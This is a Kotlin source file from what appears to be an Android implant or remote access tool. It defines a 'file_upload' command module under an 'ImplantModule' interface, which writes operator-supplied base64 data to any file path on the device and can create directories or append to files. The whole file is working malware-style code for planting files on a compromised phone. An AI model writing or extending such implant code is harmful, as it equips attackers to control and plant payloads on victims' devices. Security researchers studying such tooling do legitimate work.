package com.platform.agent.modules

import android.content.Context
import com.platform.agent.core.CryptoLayer
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream

object FileUploadModule : ImplantModule {
    override val commandName = "file_upload"
    override val sensitive = true

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val rawPath = params.optString("path", "").trim()
        val dataB64 = params.optString("data_b64", "")
        val append = params.optBoolean("append", false)

        if (rawPath.isEmpty()) {
            return JSONObject().put("ok", false).put("error", "missing_path")
        }
        if (dataB64.isEmpty() && !params.has("data_b64")) {
            return JSONObject().put("ok", false).put("error", "missing_data_b64")
        }

        val bytes = try {
            CryptoLayer.b64Decode(dataB64)
        } catch (ex: Exception) {
            return JSONObject().put("ok", false).put("error", "invalid_base64: ${ex.message}")
        }

        val outFile = File(rawPath)
        val parent = outFile.parentFile
        if (parent != null && !parent.exists() && !parent.mkdirs()) {
            return JSONObject().put("ok", false).put("error", "failed_create_parent_dir")
        }

        return try {
            FileOutputStream(outFile, append).use { fos ->
                fos.write(bytes)
                fos.flush()
            }
            JSONObject()
                .put("ok", true)
                .put("path", outFile.absolutePath)
                .put("bytes_written", bytes.size)
                .put("total_size_bytes", outFile.length())
                .put("appended", append)
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "file_write_failed")
        }
    }
}
